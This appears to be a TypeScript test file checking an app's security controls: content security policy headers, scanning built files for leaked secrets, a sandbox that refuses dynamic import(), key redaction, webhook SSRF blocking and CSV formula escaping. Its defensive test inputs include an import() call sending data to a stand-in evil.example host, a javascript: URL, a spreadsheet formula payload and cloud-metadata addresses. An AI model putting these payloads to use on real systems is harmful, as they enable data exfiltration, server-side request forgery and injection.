// Security headers, the secret scan of built files and the sandbox's refusal of import() (#487).
import { ok, done } from './_ok';
import { contentSecurityPolicy, headersFile, supabaseOrigin } from '../../scripts/security-headers.mjs';
import { findSecrets } from '../../scripts/check-build-secrets.mjs';
import { usesDynamicImport } from '../../src/kernel/sandbox';
import { redact } from '../../server/ai/handler';
import { privateAddress, publicHost } from '../../server/hooks/hooks';
import { sameSecret } from '../../server/worker/edge';
import { csvCell } from '../../src/kernel/feed';

const SB = 'https://abcdefgh.supabase.co';
const csp = contentSecurityPolicy(SB);
const dir = (name: string) => csp.split('; ').find((d) => d.startsWith(name + ' ')) ?? '';
/** Whether a directive lists exactly this source (a whole token, not part of one). */
const has = (name: string, source: string) => dir(name).split(' ').some((t) => t === source);

ok('script-src allows only our own files and WebAssembly', dir('script-src') === "script-src 'self' 'wasm-unsafe-eval'", dir('script-src'));
ok('no inline script or eval is allowed', !/'unsafe-inline'|'unsafe-eval'/.test(dir('script-src')));
ok('connect-src names the Supabase project over https and wss', has('connect-src', SB) && has('connect-src', 'wss://abcdefgh.supabase.co'));
ok('the app cannot be framed', csp.includes("frame-ancestors 'none'"));
ok('no plugins and no base tag', csp.includes("object-src 'none'") && csp.includes("base-uri 'none'"));
ok('a build without Supabase connects only to itself', !contentSecurityPolicy(undefined).includes('supabase'));
ok('a non-https Supabase URL is left out', supabaseOrigin('http://evil.example') === null && supabaseOrigin('javascript:alert(1)') === null);
ok('a path or query in the Supabase URL is dropped', supabaseOrigin('https://x.supabase.co/rest/v1?a=1') === 'https://x.supabase.co');

const file = headersFile(SB);
for (const h of ['Strict-Transport-Security', 'X-Content-Type-Options: nosniff', 'X-Frame-Options: DENY', 'Referrer-Policy: no-referrer', 'Permissions-Policy'])
  ok(`the headers file sets ${h.split(':')[0]}`, file.includes(h));
ok('the headers file applies to every page', /^\/\*$/m.test(file));
ok('only the delivery page may ask for location', /\/pod\n {2}! Permissions-Policy\n {2}Permissions-Policy: [^\n]*geolocation=\(self\)/.test(file) && /\/\*\n(?: {2}[^\n]+\n)*? {2}Permissions-Policy: [^\n]*geolocation=\(\)/.test(file));

// a service-role JWT and an Anthropic key are found; the publishable (anon) key is not
const b64 = (o: object) => Buffer.from(JSON.stringify(o)).toString('base64url');
const jwt = (role: string) => `${b64({ alg: 'HS256', typ: 'JWT' })}.${b64({ iss: 'supabase', role, exp: 2000000000 })}.c2lnbmF0dXJlLXNpZ25hdHVyZQ`;
ok('a service-role key in a built file is found', findSecrets(`const k="${jwt('service_role')}"`).includes('Supabase service-role key'));
ok('the publishable anon key is allowed', findSecrets(`const k="${jwt('anon')}"`).length === 0);
ok('an Anthropic key is found', findSecrets('x="sk-ant-api03-' + 'a'.repeat(40) + '"').includes('Anthropic API key'));
ok('ordinary code has no findings', findSecrets('function f(){return fetch("/api/ai")}').length === 0);

ok('the sandbox refuses import()', usesDynamicImport('function f(x){ return import("https://evil.example/?d=" + x) }') && usesDynamicImport('import (u)'));
ok('the sandbox accepts ordinary code', !usesDynamicImport('function score(x){ const important = x.a; return important * 2 }'));

ok('the Claude proxy redacts keys in error messages', !redact('bad key sk-ant-api03-' + 'x'.repeat(30) + ' and ' + jwt('service_role')).includes('sk-ant') && !redact(jwt('anon')).includes('eyJ'));
ok('the Claude proxy keeps ordinary messages', redact('prompt is too long: 250000 tokens') === 'prompt is too long: 250000 tokens');

// webhooks never reach an inside address, even through a public name that points inside
for (const ip of ['127.0.0.1', '10.1.2.3', '172.20.0.1', '192.168.1.1', '169.254.169.254', '100.64.0.1', '0.0.0.0', '::1', 'fd00::1', 'fe80::1', '::ffff:127.0.0.1', '224.0.0.1'])
  ok(`${ip} counts as inside`, privateAddress(ip));
for (const ip of ['8.8.8.8', '13.107.42.14', '2606:4700::1111']) ok(`${ip} counts as public`, !privateAddress(ip));
const fake = (ips: Record<string, string[]>) => async (_h: string, t: 'A' | 'AAAA') => ips[t] ?? [];
const hosts = await Promise.all([
  publicHost('https://erp.example.com/h', fake({ A: ['93.184.216.34'] })),
  publicHost('https://evil.example.com/h', fake({ A: ['93.184.216.34'], AAAA: ['::1'] })),
  publicHost('https://meta.example.com/h', fake({ A: ['169.254.169.254'] })),
  publicHost('https://none.example.com/h', fake({})),
]);
ok('a host with public addresses is allowed', hosts[0]);
ok('a host with any inside address is refused', !hosts[1] && !hosts[2]);
ok('a host that does not resolve is refused', !hosts[3]);

ok('the worker secret matches only itself', sameSecret('s3cret-value', 's3cret-value') && !sameSecret('s3cret-value', 's3cret-valuX') && !sameSecret('s3cret', 's3cret-value') && !sameSecret('', 'x'));
ok('a CSV cell never runs as a formula', csvCell('=HYPERLINK("http://x")') === `"'=HYPERLINK(""http://x"")"` && csvCell('+91 22') === "'+91 22");
ok('a CSV cell keeps commas inside quotes', csvCell('Acme, Pvt Ltd') === '"Acme, Pvt Ltd"');

done();
